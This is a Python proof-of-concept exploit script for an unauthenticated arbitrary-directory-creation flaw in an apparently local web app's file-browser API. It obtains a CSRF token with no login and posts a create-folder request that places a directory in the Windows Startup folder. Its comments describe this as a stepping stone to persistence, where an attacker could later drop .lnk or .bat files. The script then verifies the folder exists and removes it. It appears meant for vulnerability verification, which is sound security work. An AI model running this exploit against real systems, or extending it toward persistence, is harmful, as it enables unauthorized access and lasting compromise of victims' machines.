# -*- coding: utf-8 -*-
"""
exp_v6_mkdir.py -- V6 FileBrowser API Unauthorized Arbitrary Directory Creation PoC [Real Payload Version]
================================================================
sink: helpers/file_browser.py:289 (os.makedirs, create_folder)
API:  POST /api/rename_work_dir_file (action=create-folder)
Chain:   RenameWorkDirFile.process (create-folder branch)
         -> FileBrowser.create_folder -> startswith(drive root) always true
         -> os.makedirs(target_dir)

Real payload: Create a directory in the real Windows Startup directory—
  %APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\MTF6_PERSIST
  The Startup directory is a realistic persistence location (attacker can later drop .lnk/.bat).
  Create via unauthorized API and verify existence — payload effect is the vulnerability description effect:
  arbitrary location directory creation / paves the way for persistence.

Usage:
    python exp_v6_mkdir.py
Environment variables:
    TARGET=http://127.0.0.1:5000
"""
import os
import sys

import requests

TARGET = os.environ.get("TARGET", "http://127.0.0.1:5000")
HTTP_TIMEOUT = int(os.environ.get("EXP_HTTP_TIMEOUT", "20"))

# Real Windows Startup directory (persistence location)
STARTUP = os.path.join(
    os.environ.get("APPDATA", ""),
    "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
NEW_DIR_NAME = "MTF6_PERSIST"
NEW_DIR = os.path.join(STARTUP, NEW_DIR_NAME)
# FileBrowser API path is drive-relative full path (base_dir=C:\) 
BROWSER_PARENT = "/" + os.path.abspath(STARTUP).replace("\\", "/").split(":", 1)[1].lstrip("/")


def main():
    if not os.path.isdir(STARTUP):
        sys.exit("[!] Startup directory does not exist: %s" % STARTUP)

    # 1) Fresh session: no login, no credentials
    s = requests.Session()
    s.trust_env = False

    try:
        r = s.get(TARGET + "/api/csrf_token",
                  headers={"Origin": TARGET}, timeout=HTTP_TIMEOUT)
        r.raise_for_status()
        token = r.json()["token"]
    except Exception as exc:
        sys.exit("[!] Unable to get CSRF token: %s (start run_ui.py first)" % exc)

    # 2) Defensively clean up old directory
    try:
        if os.path.isdir(NEW_DIR):
            os.rmdir(NEW_DIR)
    except OSError:
        pass

    print("=" * 72)
    print("[V6] FileBrowser API Unauthorized Arbitrary Directory Creation [Real Payload: Startup Persistence Location]")
    print("=" * 72)
    print("sink: helpers/file_browser.py:289 os.makedirs (create_folder)")
    print("API:  POST /api/rename_work_dir_file (action=create-folder)")
    print("Real Startup directory: %s" % BROWSER_PARENT)
    print("Target: %s/%s" % (BROWSER_PARENT, NEW_DIR_NAME))
    print("Before creation: directory exists =", os.path.isdir(NEW_DIR))
    print()

    # 3) Unauthorized directory creation (real persistence location)
    try:
        r = s.post(TARGET + "/api/rename_work_dir_file",
                   json={"action": "create-folder", "parentPath": BROWSER_PARENT,
                         "newName": NEW_DIR_NAME, "currentPath": "/"},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=HTTP_TIMEOUT)
    except Exception as exc:
        sys.exit("[!] Request failed: %s" % exc)

    print("<<< HTTP %s | %s" % (r.status_code, r.text[:200]))
    ok = os.path.isdir(NEW_DIR)
    print()
    print("After creation: directory exists =", os.path.isdir(NEW_DIR))
    print()
    print("[V6] Result:", "VULNERABLE -- Unauthenticated directory creation in real Startup directory (persistence location reachable)"
          if ok else "Directory creation did not take effect (see response above)")
    # Cleanup
    try:
        if os.path.isdir(NEW_DIR):
            os.rmdir(NEW_DIR)
    except OSError:
        pass
    sys.exit(0 if ok else 3)


if __name__ == "__main__":
    main()
